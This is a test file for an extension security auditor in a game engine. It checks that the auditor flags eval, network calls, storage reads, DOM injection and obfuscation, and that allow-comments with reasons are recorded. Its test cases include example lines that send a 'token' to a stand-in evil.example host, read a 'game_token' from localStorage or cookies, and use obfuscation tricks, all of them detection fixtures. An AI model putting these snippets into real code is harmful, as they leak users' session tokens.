// uge-ext audit: 危ない書き方・すり抜けの書き方・難読化を見つけ、allow で通したものは報告に残す。
// 調べるのはエントリからたどれるソースだけ。組み込みのゲームはすべて通る（決まりが厳しすぎないことの確かめ）
import { afterAll, beforeAll, describe, expect, it } from "bun:test";
import { mkdir, mkdtemp, readdir, rm, writeFile } from "node:fs/promises";
import { existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { auditExtension, formatAudit, type AuditRule } from "@engine/extension-builder/audit";

let work: string;
let counter = 0;

beforeAll(async () => {
  work = await mkdtemp(join(tmpdir(), "uge-audit-"));
});
afterAll(async () => {
  await rm(work, { recursive: true, force: true });
});

/** 拡張機能を書いて調べる（files はパッケージのルートからの相対パス → 中身。エントリは index.ts） */
async function audit(files: Record<string, string>) {
  const root = join(work, `ext-${counter++}`);
  for (const [path, content] of Object.entries({
    "package.json": JSON.stringify({ name: "@test/ext", main: "index.ts" }),
    ...files,
  })) {
    await mkdir(join(root, path, ".."), { recursive: true });
    await writeFile(join(root, path), content);
  }
  return auditExtension({ root });
}

const rulesOf = async (code: string) =>
  [...new Set((await audit({ "index.ts": code })).findings.map((f) => f.rule))].sort();

describe("auditExtension", () => {
  const cases: [string, AuditRule][] = [
    ['eval("1")', "eval"],
    ['new Function("return 1")', "eval"],
    ['setTimeout("alert(1)", 1)', "eval"],
    ['window["fe" + "tch"]("x")', "computed-global"],
    ["globalThis[name]", "computed-global"],
    ['({}).constructor.constructor("x")()', "constructor"],
    ['fetch("https://evil.example/?t=" + token)', "network"],
    ["new WebSocket(url)", "network"],
    ['navigator.sendBeacon("https://evil.example", token)', "network"],
    ['window.open("https://evil.example")', "network"],
    ['location.href = "https://evil.example/?t=" + token', "network"],
    ['location.assign("https://evil.example")', "network"],
    ["new Image().src; const x = new XMLHttpRequest()", "network"],
    ['localStorage.getItem("game_token")', "storage"],
    ['globalThis.sessionStorage.getItem("x")', "storage"],
    ["document.cookie", "storage"],
    ["el.innerHTML = html", "dom-injection"],
    ['el.insertAdjacentHTML("beforeend", html)', "dom-injection"],
    ['document.createElement("script")', "dom-injection"],
    ["document.write(html)", "dom-injection"],
    ["window.parent.postMessage(token, '*')", "messaging"],
    ['new Worker("x.js")', "messaging"],
    ["import(name)", "dynamic-import"],
    ['const s = atob("ZmV0Y2g=")', "obfuscation"],
    ['const s = "\\x66\\x65\\x74\\x63\\x68"', "obfuscation"],
    ["const _0x1a2b = 1", "obfuscation"],
    ["String.fromCharCode(102, 101, 116, 99, 104)", "obfuscation"],
    [
      `const blob = "${"QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAxMjM0NTY3ODk".repeat(4)}"`,
      "obfuscation",
    ],
  ];
  for (const [code, rule] of cases) {
    it(`${rule}: ${code.slice(0, 60)}`, async () => {
      expect(await rulesOf(code)).toContain(rule);
    });
  }

  it("普通のルール・盤面のコードは通る（自分の変数・項目名・型・文章のデータ）", async () => {
    const report = await audit({
      "index.ts": `
        import { z } from "zod";
        import { createSecret } from "@takumi-mr/uge-sdk";
        type Fetch = { fetch: number };
        const fetch = (n: number) => n + 1;      // 自分の変数なら同じ名前でも構わない
        const state = { location: "town", storage: [] as number[], open: true };
        const story = "${"彼女は静かに扉を開け、雨の降る町を見下ろした。 ".repeat(10)}";
        export default { reduce: (s: Fetch) => ({ ...s, fetch: fetch(s.fetch) }), state, story, z, createSecret };
        setTimeout(() => {}, 10);
        class Board { constructor() {} }
        document.createElement("div");
        el.textContent = "ok";
      `,
    });
    expect(report.findings).toEqual([]);
  });

  it("uge-audit-allow（理由つき）で通したものは allowed に残る。理由が無ければ通さない", async () => {
    const report = await audit({
      "index.ts": [
        "// uge-audit-allow storage: クリアしたステージだけを覚える",
        'localStorage.getItem("progress");',
        'const t = sessionStorage.getItem("x"); // uge-audit-allow storage: 一時的な画面の状態',
        "// uge-audit-allow storage",
        'localStorage.getItem("no-reason");',
      ].join("\n"),
    });
    expect(report.allowed.map((f) => [f.line, f.allowedBecause])).toEqual([
      [2, "クリアしたステージだけを覚える"],
      [3, "一時的な画面の状態"],
    ]);
    expect(report.findings.map((f) => f.line)).toEqual([5]);
    expect(formatAudit(report)).toContain("review these");
  });

  it(".vue の <script> と <template>（v-html・<script>・on* の属性）を調べる", async () => {
    const report = await audit({
      "index.ts": 'export const board = () => import("./ui/Board.vue");',
      "ui/Board.vue": [
        "<template>",
        '  <div v-html="message" onclick="steal()">',
        '    <iframe src="https://evil.example" />',
        "  </div>",
        "</template>",
        '<script setup lang="ts">',
        'const token = localStorage.getItem("game_token");',
        "</script>",
      ].join("\n"),
    });
    expect(report.findings.map((f) => [f.file, f.line, f.rule])).toEqual([
      ["ui/Board.vue", 2, "dom-injection"],
      ["ui/Board.vue", 2, "dom-injection"],
      ["ui/Board.vue", 3, "dom-injection"],
      ["ui/Board.vue", 7, "storage"],
    ]);
  });

  it("エントリからたどれるファイルだけを調べ（自分のパッケージ名での import も）、バンドルに入る依存を一覧にする", async () => {
    const report = await audit({
      "package.json": JSON.stringify({ name: "@test/self", main: "index.ts" }),
      "index.ts": [
        'import { rules } from "./rules/index";',
        'import { helper } from "@test/self/lib/helper";',
        'import lodash from "lodash-es";',
        'import { GLTFLoader } from "three/addons/loaders/GLTFLoader.js";',
        'import model from "./assets/model.glb?url";',
        'import { ref } from "vue";',
        "export default [rules, helper, lodash, GLTFLoader, model, ref];",
      ].join("\n"),
      "rules/index.ts": "export const rules = 1;",
      "lib/helper.ts": 'export const helper = () => fetch("x");',
      "rules/index.test.ts": 'localStorage.getItem("not bundled");',
      "scripts/generate.ts": 'import { writeFileSync } from "node:fs"; writeFileSync("x", "");',
    });
    expect(report.files).toEqual(["index.ts", "lib/helper.ts", "rules/index.ts"]);
    expect(report.findings.map((f) => [f.file, f.rule])).toEqual([["lib/helper.ts", "network"]]);
    expect(report.dependencies).toEqual(["lodash-es", "three"]);
  });
});

describe("組み込みのゲーム", () => {
  it("すべて通る（決まりが厳しすぎない）", async () => {
    const extensionsDir = join(import.meta.dir, "..", "..", "extensions");
    const names = (await readdir(extensionsDir)).filter((n) =>
      existsSync(join(extensionsDir, n, "package.json")),
    );
    expect(names.length).toBeGreaterThan(20);
    const failures: string[] = [];
    for (const name of names) {
      const report = await auditExtension({ root: join(extensionsDir, name) });
      if (!report.ok) failures.push(`${name}:\n${formatAudit(report)}`);
    }
    expect(failures).toEqual([]);
  }, 60_000);

  it("uge-ext init の雛形もすべて通る（作ったばかりのプロジェクトが audit で落ちない）", async () => {
    const templatesDir = join(import.meta.dir, "..", "sdk", "templates");
    const names = (await readdir(templatesDir)).filter((n) =>
      existsSync(join(templatesDir, n, "template.json")),
    );
    expect(names.length).toBeGreaterThan(1);
    const failures: string[] = [];
    for (const name of names) {
      const report = await auditExtension({ root: join(templatesDir, name) });
      if (!report.ok) failures.push(`${name}:\n${formatAudit(report)}`);
    }
    expect(failures).toEqual([]);
  }, 60_000);
});
